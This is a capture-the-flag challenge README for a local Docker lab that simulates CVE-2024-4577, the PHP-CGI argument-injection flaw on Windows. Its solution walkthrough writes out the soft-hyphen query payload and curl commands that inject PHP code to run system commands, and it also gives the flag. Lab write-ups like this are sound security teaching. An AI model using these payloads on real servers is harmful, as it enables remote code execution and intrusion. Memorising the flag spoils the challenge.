# 📦 The "Secure" Legacy Archive - CVE-2024-4577 Challenge

## 📋 Challenge Information

| Field | Value |
|-------|-------|
| **Difficulty** | HARD |
| **Category** | Web - CVE Exploitation (PHP CGI Argument Injection) |
| **Points** | 450-600 (suggested) |
| **Flag** | `CTF{php_cg1_4rgum3nt_1nj3ct10n_0xAD}` |
| **CVE** | CVE-2024-4577 |

---

## 🚀 Quick Start

```bash
docker build -t legacy-archive .
docker run -d -p 48721:48721 legacy-archive
```

Access: **http://localhost:48721**

---

## 📖 Scenario

> *Welcome to RetroTech Industries' Legacy Archive!*
>
> *A Windows 98-aesthetic file storage site. The PHP code looks completely innocent - no user inputs at all!*
>
> *But the HTTP headers reveal: PHP 8.1.2, CGI Mode, Windows Server, Chinese locale...*

---

## 🎯 Vulnerability: CVE-2024-4577

### Background

Discovered by **Orange Tsai** in 2024, this vulnerability affects PHP running in CGI mode on Windows with certain locales (Chinese Traditional, Japanese).

### The Flaw

Windows "Best Fit" character mapping converts the **soft hyphen** (`0xAD` / `%AD`) to a regular **hyphen** (`-`). This allows attackers to inject CLI arguments to the PHP-CGI binary via the query string.

### Why It Works

1. PHP-CGI can accept arguments from the query string (legacy behavior)
2. Normally, hyphens in query strings are escaped
3. But soft hyphens (`%AD`) bypass the escaping
4. Windows converts soft hyphen → regular hyphen
5. Attacker injects `-d` options to modify PHP configuration

---

## 🎮 Solution Walkthrough

### Step 1: Reconnaissance

Visit the page and note the hints:
- Check HTTP headers: `X-Powered-By: PHP/8.1.2`
- HTML source contains hint: `%AD = soft hyphen, Windows maps it to '-'`
- System info shows: "PHP Version: 8.1.2 (CGI Mode)", "Locale: Chinese (Traditional)"

### Step 2: Understand CVE-2024-4577

Research the CVE and understand:
- Soft hyphen `%AD` becomes `-` on Windows
- Can inject `-d <directive>=<value>` to PHP
- Key directives:
  - `allow_url_include=1` - Allow including URLs
  - `auto_prepend_file=php://input` - Prepend POST body as PHP

### Step 3: Craft the Exploit

**URL-encoded payload:**
```
%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input
```

This becomes:
```
-d allow_url_include=1 -d auto_prepend_file=php://input
```

### Step 4: Execute

**Using curl:**
```bash
curl -X POST "http://localhost:48721/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
  -d "<?php system('cat /flag.txt'); ?>"
```

**Alternative payloads:**
```bash
# Using phpinfo
curl -X POST "http://localhost:48721/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
  -d "<?php phpinfo(); ?>"

# Using file_get_contents
curl -X POST "http://localhost:48721/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
  -d "<?php echo file_get_contents('/flag.txt'); ?>"
```

### Step 5: Get Flag

Output: `CTF{php_cg1_4rgum3nt_1nj3ct10n_0xAD}`

---

## 💡 Key Hints in Challenge

1. **HTTP Headers** - `X-Powered-By: PHP/8.1.2`, `X-Server-OS: Windows NT 6.1`
2. **HTML Info Box** - Shows "PHP 8.1.2 (CGI Mode)", "Locale: Chinese (Traditional)"
3. **HTML Comment** - Contains `%AD = soft hyphen, Windows maps it to '-'`
4. **No visible inputs** - Forces player to think about HTTP-level attacks

---

## 📚 Learning Objectives

1. **CVE Research** - Finding and understanding real-world vulnerabilities
2. **Character Encoding** - Understanding "Best Fit" mappings
3. **PHP Internals** - CGI mode vs FPM, CLI arguments
4. **RCE via Configuration** - Using `auto_prepend_file` for code execution

---

## 🗂️ Files

```
HARD/2/
├── server.py         # Python CVE-2024-4577 simulator
├── html/
│   └── index.php     # Windows 98 themed page
├── flag.txt          # The flag
├── Dockerfile
└── README.md
```

**Port:** 48721

---

## 🔗 References

- [Orange Tsai - CVE-2024-4577](https://blog.orange.tw/2024/06/cve-2024-4577-yet-another-php-rce.html)
- [PHP CGI SAPI](https://www.php.net/manual/en/features.commandline.webserver.php)
- [Windows Best-Fit Mapping](https://docs.microsoft.com/en-us/globalization/encoding/default-best-fit-mapping)

---

## 🏷️ Tags

`web` `cve` `php` `cgi` `argument-injection` `rce` `hard`
